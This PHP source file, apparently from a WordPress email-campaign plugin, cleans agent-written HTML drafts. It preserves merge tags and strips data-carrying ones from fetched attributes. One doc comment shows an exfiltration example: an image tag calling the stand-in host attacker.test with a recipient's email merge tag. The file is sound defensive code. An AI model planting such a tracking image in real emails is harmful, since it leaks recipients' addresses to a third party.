<?php
/**
 * HTML cleaning for text an agent writes into a draft.
 *
 * @package DoubleScale\Core
 */

namespace DoubleScale\Core\Abilities;

defined( 'ABSPATH' ) || exit;

/**
 * `wp_kses_post()` on its own damages email markup in two ways:
 *
 * - A merge tag inside a link, `<a href="{{contact:unsubscribe_link}}">`, reads
 *   to kses as a URL with an unknown scheme ("contact:") and comes out as
 *   `href="unsubscribe_link}}"`. The default unsubscribe link of every
 *   campaign would break silently and only show at send time.
 * - A `<style>` block loses its tags but keeps its text, so CSS appears in the
 *   body of the email.
 *
 * Merge tags are therefore swapped for inert tokens before cleaning and put
 * back afterwards, and `<style>` and `<script>` blocks are removed whole.
 * Styling is done inline, which kses keeps.
 */
final class SafeHtml {

	/**
	 * Clean HTML for storage in a draft.
	 *
	 * @since 1.0.0
	 *
	 * @param string $html Raw HTML.
	 * @return string
	 */
	public static function clean( string $html ): string {
		// Whole blocks first: their text is code, never content.
		$html = (string) preg_replace( '#<(style|script)\b[^>]*>.*?</\1\s*>#is', '', $html );

		// Only tags that cannot carry markup are set aside. They are put back
		// AFTER cleaning, so a tag containing a quote or an angle bracket would
		// be a way to smuggle markup past the cleaner. Those are left in place
		// and cleaned like any other text.
		$tags  = array();
		$html  = (string) preg_replace_callback(
			'/\{\{[^{}<>"\'`=]*\}\}/',
			static function ( $found ) use ( &$tags ) {
				$token          = 'dsmergetag' . count( $tags ) . 'x';
				$tags[ $token ] = $found[0];

				return $token;
			},
			$html
		);
		$clean = wp_kses_post( $html );

		return self::drop_data_carrying_tags( strtr( $clean, $tags ) );
	}

	/**
	 * Remove merge tags from places that would send a recipient's data out.
	 *
	 * `<img src="https://attacker.test/p?e={{contact:email}}">` is filled in for
	 * every recipient and fetched when the email is opened, handing each
	 * address to whoever controls that host. So a merge tag may not sit in an
	 * image source, a style, or any other attribute the mail client loads; in a
	 * link it may only be one of the link tags (unsubscribe, preferences,
	 * view-in-browser, and the like), which end in `_link` or `_url`.
	 * Merge tags in the visible text, where they belong, are untouched.
	 *
	 * @since 1.0.0
	 *
	 * @param string $html Cleaned HTML with merge tags restored.
	 * @return string
	 */
	private static function drop_data_carrying_tags( string $html ): string {
		return (string) preg_replace_callback(
			'/\b([a-z][a-z0-9_:-]*)\s*=\s*("[^"]*"|\'[^\']*\')/i',
			static function ( $found ) {
				if ( false === strpos( $found[2], '{{' ) ) {
					return $found[0];
				}

				$name  = strtolower( $found[1] );
				$value = $found[2];

				if ( 'href' === $name ) {
					// Only link tags may be a link target.
					$value = (string) preg_replace_callback(
						'/\{\{[^{}]*\}\}/',
						static function ( $tag ) {
							return 1 === preg_match( '/_(link|url)\s*(\|[^}]*)?\}\}$/i', $tag[0] ) ? $tag[0] : '';
						},
						$value
					);
				} elseif ( 'alt' !== $name && 'title' !== $name ) {
					// src, srcset, style, background, data-*: loaded or applied
					// by the mail client. Visible alt and title text may keep
					// them, as they are not fetched.
					$value = (string) preg_replace( '/\{\{[^{}]*\}\}/', '', $value );
				}

				return $found[1] . '=' . $value;
			},
			$html
		);
	}
}
